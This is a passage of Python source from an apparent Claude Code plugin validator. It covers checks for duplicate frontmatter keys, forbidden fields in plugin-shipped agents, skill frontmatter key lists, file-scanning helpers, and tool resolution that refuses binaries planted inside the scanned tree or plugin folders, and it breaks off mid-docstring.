# every block-scalar continuation line is indented relative to its column-0
# parent, and the first bare ``---`` closes the frontmatter — so a column-0
# ``key:`` inside a frontmatter block is a top-level key by construction. A
# multi-line FLOW collection is the one shape that can put a nested key at
# column 0 (``metadata: {`` / newline / ``foo: 1,``), so bracket depth is
# tracked and lines inside a flow collection are skipped.

# A top-level YAML mapping key: an identifier at column 0 followed by ``:`` and
# then whitespace or end-of-line. The trailing lookahead matters — YAML block
# mappings REQUIRE a space after the colon, so ``http://example.com`` (and any
# other ``word:``-prefixed value text) can never be mistaken for a key.
_FRONTMATTER_TOP_LEVEL_KEY_RE = re.compile(r"^([A-Za-z_][A-Za-z0-9_-]*)[ \t]*:(?=[ \t]|$)")


def _flow_depth_delta(line: str) -> int:
    """Net ``[``/``{`` minus ``]``/``}`` on ``line``, ignoring quoted spans.

    Used only to SKIP lines inside a multi-line flow collection, so an
    inaccurate count (e.g. a quoted span that spans lines) can only suppress a
    finding, never invent one — the fail-safe direction for a validator whose
    north star is "never call a valid agent invalid".
    """
    delta = 0
    quote: str | None = None
    escaped = False
    for ch in line:
        if quote is not None:
            if escaped:
                escaped = False
            elif quote == '"' and ch == "\\":
                escaped = True
            elif ch == quote:
                quote = None
            continue
        if ch in "'\"":
            quote = ch
        elif ch in "[{":
            delta += 1
        elif ch in "]}":
            delta -= 1
        elif ch == "#":
            break  # rest of the line is a comment
    return delta


def find_duplicate_frontmatter_keys(fm_text: str) -> list[tuple[str, list[int]]]:
    """Find top-level keys that appear more than once in raw frontmatter text.

    Args:
        fm_text: the raw text BETWEEN the frontmatter delimiters (what
            :func:`parse_frontmatter` feeds to the YAML loader).

    Returns:
        ``[(key, [1-based line numbers within fm_text])]`` for each duplicated
        key, in first-appearance order. Keys appearing once are omitted.
    """
    occurrences: dict[str, list[int]] = {}
    order: list[str] = []
    depth = 0
    for lineno, line in enumerate(fm_text.split("\n"), start=1):
        if depth <= 0:
            match = _FRONTMATTER_TOP_LEVEL_KEY_RE.match(line)
            if match:
                key = match.group(1)
                if key not in occurrences:
                    occurrences[key] = []
                    order.append(key)
                occurrences[key].append(lineno)
        depth = max(0, depth + _flow_depth_delta(line))
    return [(key, occurrences[key]) for key in order if len(occurrences[key]) > 1]


def extract_frontmatter_text(content: str) -> tuple[str, int] | None:
    """Return ``(raw frontmatter text, 1-based file line of its first line)``.

    ``None`` when ``content`` has no delimited frontmatter block. Unlike
    :func:`parse_frontmatter` this never invokes a YAML loader, so the raw text
    is available even for frontmatter the loader would reject.
    """
    content = content.lstrip("﻿")
    if not content.startswith("---"):
        return None
    lines = content.split("\n")
    if lines[0].strip() != "---":
        return None
    for idx in range(1, len(lines)):
        # Same column-0 closing-delimiter rule as parse_frontmatter (audit b07):
        # an INDENTED ``---`` is block-scalar content, not a document marker.
        if lines[idx].rstrip() == "---":
            return "\n".join(lines[1:idx]), 2
    return None


def validate_no_duplicate_frontmatter_keys(content: str, report: ValidationReport, filename: str) -> None:
    """Report a MAJOR for every duplicated top-level frontmatter key.

    MAJOR because the consequence is silent capability loss: YAML keeps the
    LAST occurrence, so the earlier value (an author's intended ``tools:``
    grant, ``description:``, ``model:`` …) is discarded with no error anywhere.
    """
    extracted = extract_frontmatter_text(content)
    if extracted is None:
        return
    fm_text, line_offset = extracted
    for key, linenos in find_duplicate_frontmatter_keys(fm_text):
        file_lines = [lineno + line_offset - 1 for lineno in linenos]
        locations = ", ".join(str(n) for n in file_lines)
        report.major(
            f"Duplicate top-level frontmatter key '{key}' (lines {locations}) — YAML keeps "
            f"the LAST occurrence, so the earlier '{key}' value is silently discarded. "
            f"Merge them into a single '{key}' entry.",
            filename,
            file_lines[0],
        )


# =============================================================================
# Plugin-shipped agent restrictions
# =============================================================================

# Fields forbidden in plugin-shipped agents for security reasons.
# Per plugins-reference.md: "For security reasons, `hooks`, `mcpServers`,
# and `permissionMode` are not supported for plugin-shipped agents."
PLUGIN_SHIPPED_AGENT_FORBIDDEN_FIELDS: tuple[str, ...] = (
    "hooks",
    "mcpServers",
    "permissionMode",
)


def is_plugin_shipped_agent(agent_path: Path) -> bool:
    """Return True if the agent file is shipped inside a Claude Code plugin.

    Heuristic: walk up from the agent file looking for the canonical plugin
    manifest `.claude-plugin/plugin.json` within 4 parent directories. This
    covers both `<plugin>/agents/foo.md` and `<plugin>/agents/subdir/foo.md`.

    Note: only `.claude-plugin/plugin.json` is accepted. A bare `plugin.json`
    at any level is NOT treated as a plugin manifest (that would produce
    false positives for unrelated projects that happen to contain a file
    named `plugin.json`, e.g. Node.js plugin configs).
    """
    try:
        agent_path = agent_path.resolve()
    except OSError:
        return False

    current = agent_path.parent
    for _ in range(4):
        if (current / ".claude-plugin" / "plugin.json").is_file():
            return True
        if current.parent == current:
            break
        current = current.parent
    return False


def validate_plugin_shipped_restrictions(
    frontmatter: dict[str, Any],
    filename: str,
    report: ValidationReport,
    is_plugin_shipped: bool,
) -> None:
    """Flag fields forbidden in plugin-shipped agents.

    Per plugins-reference.md: "For security reasons, `hooks`, `mcpServers`,
    and `permissionMode` are not supported for plugin-shipped agents."
    Non-plugin agents (user/project) can use all three.
    """
    if not is_plugin_shipped:
        return

    for field_name in PLUGIN_SHIPPED_AGENT_FORBIDDEN_FIELDS:
        if field_name in frontmatter:
            report.major(
                f"Field '{field_name}' is not supported for plugin-shipped agents "
                "(security restriction per plugins-reference.md). "
                "Remove it from the frontmatter — it only works in user/project agents.",
                filename,
            )


# Directories to skip when scanning (cache dirs, hidden dirs, etc.)
SKIP_DIRS = {
    ".ruff_cache",
    ".mypy_cache",
    ".git",
    "__pycache__",
    ".venv",
    "node_modules",
    ".pytest_cache",
    ".tox",
    "dist",
    "build",
    "*.egg-info",
    # Dev-only directories (gitignored, not shipped)
    "*_dev",
}

# Binary file extensions — used by security and encoding validators to skip binary files
BINARY_EXTENSIONS = {
    ".png",
    ".jpg",
    ".jpeg",
    ".gif",
    ".bmp",
    ".ico",
    ".webp",
    ".svg",
    ".pdf",
    ".doc",
    ".docx",
    ".xls",
    ".xlsx",
    ".ppt",
    ".pptx",
    ".zip",
    ".tar",
    ".gz",
    ".bz2",
    ".xz",
    ".7z",
    ".rar",
    ".exe",
    ".dll",
    ".so",
    ".dylib",
    ".a",
    ".o",
    ".obj",
    ".pyc",
    ".pyo",
    ".class",
    ".jar",
    ".war",
    ".woff",
    ".woff2",
    ".ttf",
    ".otf",
    ".eot",
    ".mp3",
    ".mp4",
    ".avi",
    ".mkv",
    ".mov",
    ".wav",
    ".flac",
    ".sqlite",
    ".db",
    ".sqlite3",
}

# Known Claude Code skill frontmatter fields (shared by skill validators).
# Aligned with skills.md table (16 fields) + the v2.1.186 changelog grant of
# `display-name`, `default-enabled`, `fallback`, `metadata` (which skills.md's
# table does not yet list). The changelog states these four "now accept
# kebab-case, snake_case, and camelCase" — so membership for THOSE FOUR is
# casing-tolerant via `is_known_skill_frontmatter_key()` below; every other
# key stays exact-match.
SKILL_FRONTMATTER_FIELDS = {
    "name",
    "description",
    "when_to_use",  # v2.1.98+ — supplemental trigger guidance, concatenated with description up to 1,536 char cap
    "argument-hint",
    "arguments",  # v2.1.121 — named positional args for `$<name>` substitution; space-separated string OR YAML list
    "disable-model-invocation",
    "user-invocable",
    "allowed-tools",
    "disallowed-tools",  # v2.1.152 — remove specific tools from the model while the skill is active
    "model",
    "context",
    "agent",
    "hooks",
    "effort",  # v2.1.80 — effort level for skill execution (low, medium, high, max)
    "paths",  # v2.1.84 — YAML list of globs to restrict skill activation to matching files
    "shell",  # v2.1.84 — shell for !`command` blocks: "bash" (default) or "powershell"
    "background",  # v2.1.218 — a context: fork skill runs in the background by default; set background: false to opt out
    # v2.1.186 — these four accept kebab/snake/camel; canonical (kebab) form
    # listed here, the other casings cleared by is_known_skill_frontmatter_key().
    "display-name",  # v2.1.186 — human-readable label (skill-frontmatter alias of plugin.json `displayName`)
    "default-enabled",  # v2.1.186 — opt-in enablement (skill-frontmatter alias of plugin.json `defaultEnabled`)
    "fallback",  # v2.1.186 — skill fallback config
    "metadata",  # Agent-Skills open standard (agentskills.io) free-form map; v2.1.186 `metadata.*` casing grant
    # Agent Skills spec fields Claude Code accepts (skills.md frontmatter table).
    # Outside Claude Code only the agentskills.io subset is portable, but CPV
    # validates what the runtime accepts, so both belong here.
    "license",
    "compatibility",
}

# The v2.1.186 keys that the runtime accepts in kebab-case, snake_case, AND
# camelCase. Membership for these (and ONLY these) is casing-insensitive;
# every other frontmatter key is matched exactly so typos still warn.
_CASING_TOLERANT_SKILL_KEYS = frozenset(
    {
        "display-name",
        "default-enabled",
        "fallback",
        "metadata",
    }
)

# CC v2.1.218 — frontmatter booleans accept yes/no/on/off/1/0 (case-insensitive)
# alongside true/false. YAML 1.1 (yaml.safe_load) already coerces
# yes/no/on/off/true/false to a Python bool, so the only documented literals that
# reach a validator as a NON-bool are the integers 1/0 and quoted-string forms.
# Accept all documented forms so CPV never rejects a value Claude Code accepts,
# while still rejecting genuine non-booleans (2, "maybe", a list, ...).
_FRONTMATTER_BOOL_STRINGS = frozenset({"true", "false", "yes", "no", "on", "off", "1", "0"})


def is_accepted_frontmatter_bool(value: object) -> bool:
    """True if ``value`` is a boolean Claude Code accepts in YAML frontmatter (v2.1.218)."""
    if isinstance(value, bool):
        return True
    # bool is an int subclass but is handled above, so this is a plain int here.
    if isinstance(value, int):
        return value in (0, 1)
    if isinstance(value, str):
        return value.strip().lower() in _FRONTMATTER_BOOL_STRINGS
    return False


def warn_fork_background_default(
    frontmatter: dict[str, Any],
    report: "ValidationReport",
    filename: str,
) -> None:
    """Warn when a ``context: fork`` skill leaves ``background`` unset (v2.1.218+).

    Per skills.md:271/573, ``background`` defaults to **true** for a forked
    skill: the subagent runs in the background and its result arrives LATER, so
    the turn that invoked the skill gets only a handle — no output, no error,
    no warning. Before v2.1.218 a forked skill always blocked until it finished,
    so every skill authored against the old behaviour changed meaning in place
    without its file changing. A backgrounded fork also runs with the narrower
    background-subagent tool set, so a skill whose steps need a tool outside it
    silently loses that tool too.

    WARNING, deliberately: backgrounding is a legitimate choice and Claude Code
    still waits in several documented cases (non-interactive ``-p`` / the Agent
    SDK, ``CLAUDE_CODE_DISABLE_BACKGROUND_TASKS=1``, a re-entrant invocation, a
    scheduled task). CPV cannot know which case applies, and WARNING never
    blocks — not even under ``--strict`` — so this can never fail a plugin that
    meant it. An EXPLICIT ``background:`` either way is silent: the author has
    decided, and re-asking would be noise.
    """
    if frontmatter.get("context") != "fork":
        return
    if "background" in frontmatter:
        return
    report.warning(
        "'context: fork' without an explicit 'background' — since Claude Code v2.1.218 a forked "
        "skill runs in the BACKGROUND by default, so the turn that invoked it receives only an "
        "agent handle, not the skill's result (and the fork runs with the narrower "
        "background-subagent tool set). Add 'background: false' to wait for the result in the "
        "invoking turn, or 'background: true' to state the intent explicitly.",
        filename,
    )


def _to_kebab(key: str) -> str:
    """Normalize a frontmatter key to kebab-case for casing-tolerant lookup.

    Handles snake_case (`display_name` -> `display-name`) and camelCase
    (`displayName` -> `display-name`). re2-irrelevant (pure Python str ops).
    """
    # camelCase -> kebab: insert a hyphen before an interior uppercase run.
    out: list[str] = []
    for i, ch in enumerate(key):
        if ch.isupper() and i > 0 and (key[i - 1].islower() or key[i - 1].isdigit()):
            out.append("-")
        out.append(ch.lower())
    return "".join(out).replace("_", "-")


def is_known_skill_frontmatter_key(key: str) -> bool:
    """True iff `key` is a recognized skill frontmatter key.

    Exact match against SKILL_FRONTMATTER_FIELDS for the stable keys; for the
    four v2.1.186 casing-tolerant keys, normalize kebab/snake/camel before
    comparing so `displayName`, `display_name`, and `display-name` all clear,
    while an unrelated typo (`displaynam`, `defaultEnable`) still fails.
    """
    if key in SKILL_FRONTMATTER_FIELDS:
        return True
    return _to_kebab(key) in _CASING_TOLERANT_SKILL_KEYS


# Skill template-substitution variables recognised by skills.md (v2.1.121).
# Static set: keys never beginning with `$ARGUMENTS[`, `$<digit>` (positional),
# or `$<name>` (when `<name>` matches a frontmatter `arguments:` entry).
# These three patterns are recognised programmatically by the substitution
# parser, not as literal strings.
SKILL_SUBSTITUTION_VARS_LITERAL: frozenset[str] = frozenset(
    {
        "$ARGUMENTS",
        "${CLAUDE_SESSION_ID}",
        "${CLAUDE_EFFORT}",  # v2.1.120 — current effort level
        "${CLAUDE_SKILL_DIR}",  # absolute path to the directory containing SKILL.md
        "${CLAUDE_PLUGIN_ROOT}",  # plugin's root dir (env var, also resolves in skill content)
        "${CLAUDE_PLUGIN_DATA}",  # plugin's per-user data dir
        "${CLAUDE_PROJECT_DIR}",  # project root
    }
)

# Pattern matchers for the dynamic substitution forms.
SKILL_SUBSTITUTION_INDEXED_RE = re.compile(r"\$ARGUMENTS\[(\d+)\]")  # $ARGUMENTS[0]
SKILL_SUBSTITUTION_POSITIONAL_RE = re.compile(r"\$(\d+)\b")  # $0, $1, $2 …
SKILL_SUBSTITUTION_NAMED_RE = re.compile(r"\$([A-Za-z_][A-Za-z0-9_]*)\b")  # $name (must match arguments: entry)


def is_binary_file(file_path: Path) -> bool:
    """Check if a file is binary based on extension or content."""
    # Check extension first (fast path)
    if file_path.suffix.lower() in BINARY_EXTENSIONS:
        return True
    # Check file content for null bytes (binary indicator)
    try:
        with open(file_path, "rb") as f:
            chunk = f.read(8192)
            return b"\x00" in chunk
    except (OSError, PermissionError):
        return True  # Treat unreadable files as binary


def is_scannable_text_file(file_path: Path) -> bool:
    """True when ``file_path`` is a TEXT file that content scanners must read.

    Point 1 (v2.114.0) — CPV scans EVERY text file, regardless of its
    extension. A malicious payload (or an accidental private-info leak) can
    hide in ANY non-code text file — ``.info``, ``.ini``, ``.cfg``, ``.rst``,
    ``.properties``, ``.env``, ``.desktop``, a bare extension-less ``LICENSE``
    — that a ``SKILL.md`` / agent / command / rule references and instructs
    the agent to read or execute. The legacy ``SCANNABLE_EXTENSIONS`` /
    ``_SCAN_EXTENSIONS`` allowlists silently skipped every extension they
    didn't enumerate, which is exactly the arbitrary-extension evasion
    vector: park the payload in ``payload.info`` and the old gate never
    looked at it.

    The gate is now CONTENT-based, not suffix-based: a file is scannable iff
    it is not binary. Binary files return ``False`` here — callers that only
    do text-regex (private-info, absolute-path, marketplace) correctly skip
    them (reading a binary as UTF-8 yields garbage and FP noise), while
    callers that own a dedicated binary scanner (skillaudit) route binaries
    separately and do NOT rely on this helper.

    This STRICTLY EXPANDS coverage: every extension the old allowlists kept
    was a text extension, so ``not is_binary_file`` is a superset of the old
    gate plus every previously-skipped text extension.
    """
    return not is_binary_file(file_path)


def should_skip_directory(dir_name: str) -> bool:
    """Check if a directory should be skipped during scanning."""
    # Direct match against SKIP_DIRS
    if dir_name in SKIP_DIRS:
        return True
    # Wildcard patterns (e.g., *.egg-info) — use fnmatch for correct glob semantics
    for skip_pattern in SKIP_DIRS:
        if "*" in skip_pattern:
            if fnmatch.fnmatch(dir_name, skip_pattern):
                return True
    return False


# =============================================================================
# Issue #16 helpers — vendored-path skip + npm-shape detection + cpv config
# =============================================================================

# Conventional vendored-code root directory names. UNTRACKED content under any
# of these subtrees (an installed node_modules/, a local build/) is skipped from
# path-based, link-based, and content-based rules; git-tracked content under
# them is always scanned (task G, issues #237 / #257 — see is_vendored_path).
# Matches the same set used by scripts/cpv_codemod.py (issue #17).
VENDORED_DIR_NAMES: frozenset[str] = frozenset(
    {
        "external",
        "vendor",
        "vendored",
        "third_party",
        "third-party",
        "node_modules",
        ".venv",
        "venv",
        "dist",
        "build",
        ".git",
        "__pycache__",
    }
)

# npm-package shape regex (issue #16 category C). Strings matching any of
# these forms are NOT paths and must be excluded from backtick-to-link
# detection:
#   * @scope/name           e.g. @google/design.md, @babel/core.md
#   * @scope/name@version   e.g. @babel/standalone@7.29.0
#   * name@version          e.g. react@18.3.1, lodash@4.17.21
#   * id/version            e.g. diagram-ir/1.0, my-schema/2.3
_NPM_SHAPE_RE = re.compile(
    r"^("
    r"@[a-z0-9][\w.-]*/[a-z0-9][\w.-]*(@[\w.-]+)?"
    r"|[a-z0-9][\w.-]*@[\w.-]+"
    r"|[a-z0-9][\w.-]*/\d+\.\d+"
    r")$",
    re.IGNORECASE,
)


@functools.lru_cache(maxsize=128)
def _read_gitmodules_paths(plugin_root_str: str) -> frozenset[str]:
    """Return paths declared in `<plugin_root>/.gitmodules` (cached)."""
    plugin_root = Path(plugin_root_str)
    gm = plugin_root / ".gitmodules"
    if not gm.is_file():
        return frozenset()
    paths: set[str] = set()
    for line in gm.read_text(encoding="utf-8", errors="replace").splitlines():
        m = re.match(r"^\s*path\s*=\s*(.+?)\s*$", line)
        if m:
            paths.add(m.group(1).strip().rstrip("/"))
    return frozenset(paths)


@functools.lru_cache(maxsize=128)
def _load_cpv_config_cached(plugin_root_str: str) -> dict[str, object]:
    """Load the optional `cpv` block from `<plugin_root>/.claude-plugin/plugin.json`.

    Returns an empty dict if the manifest is missing or has no `cpv` block.
    The scanned plugin can no longer opt out of any CPV rule through this block
    (owner policy, issues #237 / TRDD-02e1672b): `exclude_paths`, `allow_root_dirs`,
    `allow_orchestrator_traversal`, `skillaudit_advisory`, `strip.allowed_submodule_urls` and
    `strip.require_url_allowlist` are declared INERT and warned about (see
    ``INERT_CPV_KEYS`` / ``warn_inert_cpv_keys``). The two `strip.*` keys are
    also dropped on read by ``cpv_validate_gitmodules._read_strip_block``, so no
    reader honors them.

    REMOVED (TRDD-021250b5): the skill-size overrides ``max_chars`` /
    ``max_lines`` / ``skill_size_severity``. Skill/agent/command size limits are
    token-based and non-negotiable — a validator must not be configurable into
    passing a plugin the runtime will silently truncate. A plugin that still
    declares any of them gets a fail-loud WARNING (see
    ``removed_cpv_size_keys_present``).
    """
    manifest = Path(plugin_root_str) / ".claude-plugin" / "plugin.json"
    if not manifest.is_file():
        return {}
    try:
        raw = json.loads(manifest.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return {}
    cpv_block = raw.get("cpv", {})
    return cpv_block if isinstance(cpv_block, dict) else {}


def load_cpv_config(plugin_root: Path) -> dict[str, object]:
    """Public wrapper around the cached config loader."""
    return _load_cpv_config_cached(str(plugin_root.resolve()))


def load_strip_config(plugin_root: Path) -> dict[str, object]:
    """Return the `cpv.strip` block from plugin.json (or {}).

    TRDD-793ac32a: the strip-dev-parts feature is configured per-plugin
    via this block. Schema:

        {"cpv": {"strip": {
            "extract": [
                {"src": "tests/", "submodule": "owner/<plugin>-tests",
                 "submodule_path": "dev/tests/",
                 "submodule_commit_sha": "0123abc..."}
            ],
            "keep_in_main":            ["tests/fixtures/small-snippets/"],
            "keep_dev_configs":        false,
            "symlinks_for_devs":       true
        }}}

    (`allowed_submodule_urls` / `require_url_allowlist` are no longer part of
    the schema: CPV owns the submodule allowlist, issue #237.)

    Returns an empty dict if the plugin has no cpv.strip block. Both
    `validate_plugin.py` (publish-time allowlist rule) and
    `cpv_strip_dev.py` (the engine) consume this loader so they stay
    in lockstep on parsing.
    """
    cpv = load_cpv_config(plugin_root)
    strip = cpv.get("strip")
    if not isinstance(strip, dict):
        return {}
    # Issue #237: the submodule-allowlist keys are INERT (the allowlist is
    # CPV-owned). Drop them here so no caller of this loader can read them back.
    inert = {key[1] for key in INERT_CPV_KEYS if len(key) == 2 and key[0] == "strip"}
    return {k: v for k, v in strip.items() if k not in inert}


# Task G (issues #237 / #257, owner policy "everything that is git tracked must be
# scanned, no exceptions"): the vendored-dir skip may only drop content git does
# NOT track. Both answers are cached for the process lifetime: a positive in
# _GIT_INDEX_PATHS, a negative (None sentinel) in _GIT_INDEX_NEGATIVE. Caching a
# negative cannot hide anything, because "not a usable git tree" means the skip
# drops NOTHING; it only stops a non-git tree paying one `git rev-parse` per
# scanned file (measured 109.7 s vs 29.2 s). Both dicts and the lru_cache are
# cleared between tests by the conftest suite-pollution fixture.
_GIT_INDEX_PATHS: dict[str, Path] = {}
_GIT_INDEX_NEGATIVE: dict[str, None] = {}


def _cpv_lint_sandbox() -> Any | None:
    """CPV's own ``cpv_lint_sandbox`` module, or None when that name would load from anywhere else.

    WHY lazy and origin-checked: the sandbox imports this module lazily (``run_tool``), so a function-level import
    makes no cycle; and a module of that name found outside CPV's scripts/ directory (sys.path can hold a cwd)
    must never run, so the file is located with ``find_spec`` BEFORE the import executes anything.
    """
    here = Path(__file__).resolve().parent
    loaded = sys.modules.get("cpv_lint_sandbox")
    if loaded is None:
        import importlib.util  # noqa: PLC0415

        try:
            spec = importlib.util.find_spec("cpv_lint_sandbox")
        except (ImportError, ValueError):
            return None
        if spec is None or not spec.origin or Path(spec.origin).resolve().parent != here:
            return None
        import cpv_lint_sandbox  # noqa: PLC0415

        loaded = cpv_lint_sandbox
    mod_file = getattr(loaded, "__file__", None)
    if not mod_file or Path(mod_file).resolve().parent != here:
        return None
    return loaded


def _marked_ancestors(real_path: str, markers: tuple[str, ...]) -> list[str]:
    """``real_path`` and every ancestor of it that holds one of ``markers``, OUTERMOST first."""
    found: list[str] = []
    cur = real_path
    while True:
        if any(os.path.lexists(os.path.join(cur, m)) for m in markers):
            found.append(cur)
        parent = os.path.dirname(cur)
        if parent == cur:
            return found[::-1]
        cur = parent


def _executable_names(name: str) -> list[str]:
    """``name`` plus the PATHEXT spellings Windows looks up for a bare name (just ``name`` elsewhere)."""
    if os.name == "nt" and not os.path.splitext(name)[1]:
        return [name + ext for ext in os.environ.get("PATHEXT", ".EXE").split(os.pathsep) if ext] + [name]
    return [name]


def resolve_tool_outside_tree(name: str, roots: Sequence[str], path_value: str | None = None) -> tuple[str, str] | None:
    """Resolve program ``name`` to an absolute file that lives outside every one of ``roots``.

    Returns ``(absolute binary, filtered PATH)`` or None. The PATH (``path_value``, default the process PATH) loses
    its empty and relative entries and every entry inside a root (``cpv_lint_sandbox.filter_path``, the rule the
    lint sandbox applies to linters); the remaining entries are tried in order and a candidate whose realpath is
    inside a root is skipped, so a planted symlink outside the tree that points into it is passed over, not run.
    An absolute ``name`` (a pinned binary) gets the same containment check; a relative name with a separator is
    refused. Pass the filtered PATH as the child PATH, so nothing the program starts by name comes from a root
    either. lane-534 / TRDD-HD4ANIV5.

    WHY containment through ``filter_path``: it keeps an absolute entry only when it is NOT inside the root,
    compared by inode (a string compare failed on case-insensitive APFS, TRDD-Y633WUHQ A2), so one realpath given
    as a one-entry PATH answers "is this file inside the root" by the sandbox's own rule. WHY a file check and not
    ``shutil.which``/``resolve_spawn_argv``: several test suites replace ``shutil.which`` module-wide with a
    one-argument fake, and every ``_git_run`` under them then raised TypeError (measured 2026-12-11 in 36 tests).
    """
    sandbox = _cpv_lint_sandbox()
    if sandbox is None:
        return None
    reals = [os.path.realpath(r) for r in roots]
    filtered = os.environ.get("PATH", os.defpath) if path_value is None else path_value
    for real in reals:
        filtered = sandbox.filter_path(filtered, real)

    def _outside(path: str) -> bool:
        # A realpath holding the PATH separator cannot be judged as a one-entry PATH: refuse it.
        return os.pathsep not in path and all(sandbox.filter_path(path, real) for real in reals)

    if os.path.isabs(name):
        candidates = [name]
    elif os.sep in name or (os.altsep is not None and os.altsep in name):
        return None
    else:
        candidates = [
            os.path.join(entry, exe) for entry in filtered.split(os.pathsep) if entry for exe in _executable_names(name)
        ]
    for cand in candidates:
        if os.path.isfile(cand) and os.access(cand, os.X_OK) and _outside(os.path.realpath(cand)):
            return cand, filtered
    return None


def _claude_plugin_dirs() -> list[str]:
    """The folders where Claude Code keeps installed plugins: ``plugins/`` of ``~/.claude`` and of $CLAUDE_CONFIG_DIR."""
    bases = [os.path.join(os.path.expanduser("~"), ".claude")]
    config_dir = os.environ.get("CLAUDE_CONFIG_DIR", "")
    if config_dir and os.path.isabs(config_dir):
        bases.append(config_dir)
    return [os.path.join(base, "plugins") for base in bases]


def _home_chain() -> frozenset[str]:
    """realpath(HOME) and every ancestor of it."""
    chain: set[str] = set()
    cur = os.path.realpath(os.path.expanduser("~"))
    while True:
        chain.add(cur)
        parent = os.path.dirname(cur)
        if parent == cur:
            return frozenset(chain)
        cur = parent


def _scan_tool_bound(roots: Sequence[str | os.PathLike[str]], home_chain: frozenset[str]) -> list[str]:
    """The realpaths no program may come from: each root and every ``.claude-plugin``/``.git`` ancestor of it.

    WHY ancestors: a caller may pass a staging copy or a subfolder, while the marketplace or repository that holds
    the target is untrusted too. WHY HOME and its ancestors are never added: HOME holds the user's own tool folders
    (``~/.local/bin``, ``~/go/bin``); a HOME that is a git repository would otherwise hide every scanner there.
    """
    bound: list[str] = []
    for root in roots:
        for spelling in {os.path.realpath(root), os.path.abspath(root)}:
            real = os.path.realpath(spelling)
            if real not in bound:
                bound.append(real)
            for found in _marked_ancestors(spelling, (".claude-plugin", ".git")):
                real_found = os.path.realpath(found)
                if real_found not in home_chain and real_found not in bound:
                    bound.append(real_found)
    return bound


def _stat_id(path: str, cache: dict[str, tuple[int, int] | None]) -> tuple[int, int] | None:
    """(st_dev, st_ino) of ``path``, or None when it cannot be stat-ed; memoised in ``cache`` for one pass."""
    if path not in cache:
        try:
            st = os.stat(path)
        except (OSError, ValueError):
            cache[path] = None
        else:
            cache[path] = (st.st_dev, st.st_ino)
    return cache[path]


def _inside_ids(real: str, ids: set[tuple[int, int]], cache: dict[str, tuple[int, int] | None]) -> bool:
    """True when ``real`` or one of its ancestors IS one of the folders in ``ids``.

    WHY identity and not a string prefix: a string compare failed on case-insensitive APFS (TRDD-Y633WUHQ A2),
    the same reason ``cpv_lint_sandbox._under`` compares by identity.
    """
    if not ids:
        return False
    cur = real
    while True:
        ident = _stat_id(cur, cache)
        if ident is not None and ident in ids:
            return True
        parent = os.path.dirname(cur)
        if parent == cur:
            return False
        cur = parent


def _ids_of(paths: Sequence[str], cache: dict[str, tuple[int, int] | None]) -> set[tuple[int, int]]:
    return {ident for p in paths if (ident := _stat_id(os.path.realpath(p), cache)) is not None}


def _own_venv_ids(cache: dict[str, tuple[int, int] | None]) -> set[tuple[int, int]]:
    """Identity of CPV own interpreter prefix when it is a virtual environment (``sys.prefix != sys.base_prefix``).

    WHY only a venv: a venv is CPV own environment (its checkout, or the plugin data folder), while a base
    interpreter prefix such as ``/usr`` would exempt far more than CPV own tools.
    """
    return _ids_of([sys.prefix], cache) if sys.prefix != sys.base_prefix else set()


def _in_claude_plugin(
    real: str,
    plugin_ids: set[tuple[int, int]],
    prefix_ids: set[tuple[int, int]],
    home_chain: frozenset[str],
    cache: dict[str, tuple[int, int] | None],
) -> bool:
    """True when ``real`` lies in a Claude Code plugin install folder or below a folder marked by ``.claude-plugin``.

    WHY: Claude Code puts the ``bin/`` of every enabled plugin on PATH, so a plugin can plant a program named like
    a scanner; a ``--plugin-dir`` plugin lives anywhere, hence the marker walk. HOME and its ancestors are not
    judged by the marker (a HOME holding ``.claude-plugin`` would otherwise hide every user tool). CPV own venv
    (``prefix_ids``) is exempt: CPV installed as a plugin runs its tools from its own venv.
    """
    if _inside_ids(real, prefix_ids, cache):
        return False
    if _inside_ids(real, plugin_ids, cache):
        return True
    cur = real
    while True:
        if cur not in home_chain and os.path.lexists(os.path.join(cur, ".claude-plugin")):
            return True
        parent = os.path.dirname(cur)
        if parent == cur:
            return False
        cur = parent


def _memo_realpath(path: str, memo: dict[str, str], hops: list[int]) -> str:
    """``os.path.realpath`` for POSIX with a memo shared across calls of one pass.

    WHY: resolving every link of every PATH folder with ``os.path.realpath`` cost 21019 lstat calls and 0.44 s
    (cProfile, about 2000 links, 2026-12-11); links of one package manager share their parent folders, so a memo
    of resolved prefixes removes most of them. Components are resolved left to right from an already-real
    prefix, so ``..`` is applied to a real folder (sound with symlinks). ``hops`` caps link expansions at 64
    (a loop gives the unresolved spelling, which then matches no root).
    """
    cur = os.sep
    for comp in path.split(os.sep):
        if comp in ("", "."):
            continue
        if comp == "..":
            cur = os.path.dirname(cur)
            continue
        nxt = os.path.join(cur, comp)
        if nxt in memo:
            cur = memo[nxt]
            continue
        resolved = nxt
        if os.path.islink(nxt) and hops[0] < 64:
            hops[0] += 1
            try:
                target = os.readlink(nxt)
            except OSError:
                target = ""
            if target:
                resolved = _memo_realpath(target if os.path.isabs(target) else os.path.join(cur, target), memo, hops)
        memo[nxt] = resolved
        cur = resolved
    return cur


# Resolved targets of the symlinks in each PATH folder, keyed by (folder, its st_mtime_ns), with the device of
# each target (None when it does not exist). WHY only the resolution is remembered, never a keep/drop verdict:
# the import-time call has no roots, and a later call with the target as root must still drop a folder that
# links into it (tested). Resolving about 2000 links is the costly part and does not depend on the roots.
_LINK_TARGETS: dict[tuple[str, int], list[tuple[str, int | None]]] = {}


def _link_targets(entry: str) -> list[tuple[str, int | None]]:
    """(realpath, st_dev or None) of every symlink directly in folder ``entry``; memoised per folder state."""
    try:
        key = (entry, os.stat(entry).st_mtime_ns)
    except (OSError, ValueError):
        return []
    if key not in _LINK_TARGETS:
        try:
            with os.scandir(entry) as it:
                links = [e.path for e in it if e.is_symlink()]
        except OSError:
            links = []
        memo: dict[str, str] = {}
        targets: list[tuple[str, int | None]] = []
        for link in links:
            real = os.path.realpath(link) if os.name == "nt" else _memo_realpath(link, memo, [0])
            try:
                dev: int | None = os.stat(real).st_dev
            except (OSError, ValueError):
                dev = None  # dangling now: still judged, its target could appear later
            targets.append((real, dev))
        _LINK_TARGETS[key] = targets
    return _LINK_TARGETS[key]


def _folder_links_into(
    entry: str,
    root_ids: set[tuple[int, int]],
    plugin_ids: set[tuple[int, int]],
    prefix_ids: set[tuple[int, int]],
    cache: dict[str, tuple[int, int] | None],
) -> str | None:
    """Why folder ``entry`` must leave PATH because of a symlink it holds, or None to keep it.

    A link whose target lies inside an inspected root, or inside a Claude Code plugin INSTALL folder
    (``<config>/plugins``; CPV own venv exempt). WHY the whole folder is dropped: a bare program name is looked up
